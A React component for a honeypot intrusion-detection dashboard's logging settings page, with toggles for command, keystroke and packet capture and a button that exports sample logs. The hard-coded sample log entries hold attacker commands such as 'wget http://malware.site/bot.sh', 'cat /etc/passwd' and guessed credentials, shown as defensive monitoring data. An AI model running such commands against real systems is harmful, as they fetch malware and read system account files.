import { useState } from 'react';
import { motion } from 'framer-motion';
import { Layout } from '@/components/layout/Layout';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Label } from '@/components/ui/label';
import { Switch } from '@/components/ui/switch';
import { Badge } from '@/components/ui/badge';
import { Progress } from '@/components/ui/progress';
import { Separator } from '@/components/ui/separator';
import { toast } from '@/hooks/use-toast';
import {
  FileText,
  Terminal,
  HardDrive,
  Keyboard,
  FolderOpen,
  Wifi,
  Save,
  Download,
  RefreshCw,
} from 'lucide-react';
import { defaultLoggingConfig } from '@/lib/securityData';

const LoggingMonitoring = () => {
  const [config, setConfig] = useState(defaultLoggingConfig);

  const handleSave = () => {
    toast({
      title: 'Logging Configuration Updated',
      description: 'All logging settings have been saved.',
    });
  };

  const loggingStats = [
    { label: 'Total Log Size', value: '2.4 GB', max: config.maxLogSize, current: 2400, icon: HardDrive },
    { label: 'Commands Logged', value: '45,892', icon: Terminal },
    { label: 'Keystrokes Captured', value: '156,234', icon: Keyboard },
    { label: 'Files Accessed', value: '3,421', icon: FolderOpen },
    { label: 'Network Packets', value: '1.2M', icon: Wifi },
  ];

  return (
    <Layout>
      <div className="mb-6">
        <div className="flex items-center gap-2">
          <FileText className="h-6 w-6 text-cyber-cyan" />
          <h1 className="text-2xl font-bold text-foreground">Logging & Monitoring</h1>
        </div>
        <p className="text-muted-foreground">
          Configure advanced logging, keystroke capture, and packet analysis
        </p>
      </div>

      {/* Stats Cards */}
      <div className="grid grid-cols-1 md:grid-cols-5 gap-4 mb-6">
        {loggingStats.map((stat, index) => (
          <motion.div
            key={stat.label}
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            transition={{ delay: index * 0.1 }}
          >
            <Card className="glass-card">
              <CardContent className="pt-6">
                <div className="flex items-center gap-3">
                  <div className="p-2 rounded-lg bg-cyber-cyan/20">
                    <stat.icon className="h-4 w-4 text-cyber-cyan" />
                  </div>
                  <div>
                    <p className="text-lg font-bold text-foreground">{stat.value}</p>
                    <p className="text-xs text-muted-foreground">{stat.label}</p>
                  </div>
                </div>
              </CardContent>
            </Card>
          </motion.div>
        ))}
      </div>

      {/* Logging Options */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6 mb-6">
        <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} transition={{ delay: 0.5 }}>
          <Card>
            <CardHeader>
              <div className="flex items-center gap-2">
                <Terminal className="h-5 w-5 text-cyber-green" />
                <CardTitle>Logging Features</CardTitle>
              </div>
              <CardDescription>Enable different types of activity logging</CardDescription>
            </CardHeader>
            <CardContent className="space-y-4">
              <div className="flex items-center justify-between p-3 rounded-lg bg-muted/50">
                <div className="flex items-center gap-3">
                  <Terminal className="h-5 w-5 text-cyber-cyan" />
                  <div>
                    <Label>Command Logging</Label>
                    <p className="text-xs text-muted-foreground">Log all executed commands</p>
                  </div>
                </div>
                <Switch
                  checked={config.commandLogging}
                  onCheckedChange={(checked) =>
                    setConfig({ ...config, commandLogging: checked })
                  }
                />
              </div>

              <div className="flex items-center justify-between p-3 rounded-lg bg-muted/50">
                <div className="flex items-center gap-3">
                  <Keyboard className="h-5 w-5 text-cyber-purple" />
                  <div>
                    <Label>Keystroke Logging</Label>
                    <p className="text-xs text-muted-foreground">Capture all keystrokes</p>
                  </div>
                </div>
                <Switch
                  checked={config.keystrokeLogging}
                  onCheckedChange={(checked) =>
                    setConfig({ ...config, keystrokeLogging: checked })
                  }
                />
              </div>

              <div className="flex items-center justify-between p-3 rounded-lg bg-muted/50">
                <div className="flex items-center gap-3">
                  <FolderOpen className="h-5 w-5 text-cyber-orange" />
                  <div>
                    <Label>File Access Logging</Label>
                    <p className="text-xs text-muted-foreground">Track file operations</p>
                  </div>
                </div>
                <Switch
                  checked={config.fileAccessLogging}
                  onCheckedChange={(checked) =>
                    setConfig({ ...config, fileAccessLogging: checked })
                  }
                />
              </div>

              <div className="flex items-center justify-between p-3 rounded-lg bg-muted/50">
                <div className="flex items-center gap-3">
                  <Wifi className="h-5 w-5 text-cyber-blue" />
                  <div>
                    <Label>Packet Capture (PCAP)</Label>
                    <p className="text-xs text-muted-foreground">Full network traffic capture</p>
                  </div>
                </div>
                <Switch
                  checked={config.pcapEnabled}
                  onCheckedChange={(checked) => setConfig({ ...config, pcapEnabled: checked })}
                />
              </div>
            </CardContent>
          </Card>
        </motion.div>

        <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} transition={{ delay: 0.6 }}>
          <Card>
            <CardHeader>
              <div className="flex items-center gap-2">
                <HardDrive className="h-5 w-5 text-cyber-orange" />
                <CardTitle>Storage Settings</CardTitle>
              </div>
              <CardDescription>Configure log storage and retention</CardDescription>
            </CardHeader>
            <CardContent className="space-y-6">
              <div className="space-y-2">
                <Label htmlFor="logPath">Log Directory</Label>
                <Input
                  id="logPath"
                  value={config.logPath}
                  onChange={(e) => setConfig({ ...config, logPath: e.target.value })}
                  className="font-mono"
                />
              </div>

              <div className="grid grid-cols-2 gap-4">
                <div className="space-y-2">
                  <Label htmlFor="retention">Retention (days)</Label>
                  <Input
                    id="retention"
                    type="number"
                    value={config.logRetentionDays}
                    onChange={(e) =>
                      setConfig({ ...config, logRetentionDays: parseInt(e.target.value) })
                    }
                  />
                </div>
                <div className="space-y-2">
                  <Label htmlFor="maxSize">Max Size (MB)</Label>
                  <Input
                    id="maxSize"
                    type="number"
                    value={config.maxLogSize}
                    onChange={(e) =>
                      setConfig({ ...config, maxLogSize: parseInt(e.target.value) })
                    }
                  />
                </div>
              </div>

              <Separator />

              <div className="space-y-2">
                <div className="flex justify-between text-sm">
                  <span className="text-muted-foreground">Storage Used</span>
                  <span className="font-mono text-foreground">2.4 GB / {config.maxLogSize} MB</span>
                </div>
                <Progress value={(2400 / config.maxLogSize) * 100} className="h-2" />
              </div>

              <div className="flex gap-2">
                <Button
                  variant="outline"
                  className="flex-1"
                  onClick={() => {
                    // Create sample log data for export
                    const logData = `# Honeypot IDS Logs Export
# Generated: ${new Date().toISOString()}
# Path: ${config.logPath}

[2024-01-10 15:42:31] SSH 192.168.1.45 Command: cat /etc/passwd
[2024-01-10 15:42:28] SSH 192.168.1.45 Login attempt: root:admin123
[2024-01-10 15:42:15] HTTP 45.33.32.156 GET /admin/config.php
[2024-01-10 15:41:58] SSH 185.220.101.24 Command: wget http://malware.site/bot.sh
[2024-01-10 15:41:45] Telnet 103.124.107.0 Connection established
[2024-01-10 15:40:32] SSH 192.168.1.45 Command: ls -la /root/
[2024-01-10 15:39:18] HTTP 45.33.32.156 POST /wp-admin/admin-ajax.php
[2024-01-10 15:38:05] SSH 185.220.101.24 Failed login: admin:password123
`;
                    const blob = new Blob([logData], { type: 'text/plain' });
                    const url = URL.createObjectURL(blob);
                    const a = document.createElement('a');
                    a.href = url;
                    a.download = `honeypot-logs-${new Date().toISOString().split('T')[0]}.txt`;
                    document.body.appendChild(a);
                    a.click();
                    document.body.removeChild(a);
                    URL.revokeObjectURL(url);
                    toast({
                      title: 'Logs Exported',
                      description: 'Log file has been downloaded successfully.',
                    });
                  }}
                >
                  <Download className="h-4 w-4 mr-1" />
                  Export Logs
                </Button>
                <Button
                  variant="outline"
                  className="flex-1"
                  onClick={() => {
                    toast({
                      title: 'Logs Rotated',
                      description: 'Log files have been rotated and archived.',
                    });
                  }}
                >
                  <RefreshCw className="h-4 w-4 mr-1" />
                  Rotate Logs
                </Button>
              </div>
            </CardContent>
          </Card>
        </motion.div>
      </div>

      {/* Log Preview */}
      <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} transition={{ delay: 0.7 }}>
        <Card>
          <CardHeader>
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-2">
                <Terminal className="h-5 w-5 text-cyber-cyan" />
                <CardTitle>Recent Log Entries</CardTitle>
              </div>
              <Badge className="bg-cyber-green/20 text-cyber-green">Live</Badge>
            </div>
          </CardHeader>
          <CardContent>
            <div className="bg-slate-950 rounded-lg p-4 font-mono text-sm overflow-x-auto">
              <div className="space-y-1 text-slate-300">
                <div>
                  <span className="text-cyber-cyan">[2024-01-10 15:42:31]</span>{' '}
                  <span className="text-cyber-yellow">SSH</span>{' '}
                  <span className="text-cyber-green">192.168.1.45</span>{' '}
                  Command: <span className="text-cyber-orange">cat /etc/passwd</span>
                </div>
                <div>
                  <span className="text-cyber-cyan">[2024-01-10 15:42:28]</span>{' '}
                  <span className="text-cyber-yellow">SSH</span>{' '}
                  <span className="text-cyber-green">192.168.1.45</span>{' '}
                  Login attempt: <span className="text-cyber-red">root:admin123</span>
                </div>
                <div>
                  <span className="text-cyber-cyan">[2024-01-10 15:42:15]</span>{' '}
                  <span className="text-cyber-purple">HTTP</span>{' '}
                  <span className="text-cyber-green">45.33.32.156</span>{' '}
                  GET <span className="text-cyber-orange">/admin/config.php</span>
                </div>
                <div>
                  <span className="text-cyber-cyan">[2024-01-10 15:41:58]</span>{' '}
                  <span className="text-cyber-yellow">SSH</span>{' '}
                  <span className="text-cyber-green">185.220.101.24</span>{' '}
                  Command: <span className="text-cyber-orange">wget http://malware.site/bot.sh</span>
                </div>
                <div>
                  <span className="text-cyber-cyan">[2024-01-10 15:41:45]</span>{' '}
                  <span className="text-cyber-blue">Telnet</span>{' '}
                  <span className="text-cyber-green">103.124.107.0</span>{' '}
                  Connection established
                </div>
              </div>
            </div>
          </CardContent>
        </Card>
      </motion.div>

      {/* Save Button */}
      <div className="mt-6 flex justify-end">
        <Button onClick={handleSave} className="cyber-glow">
          <Save className="mr-2 h-4 w-4" />
          Save Logging Configuration
        </Button>
      </div>
    </Layout>
  );
};

export default LoggingMonitoring;
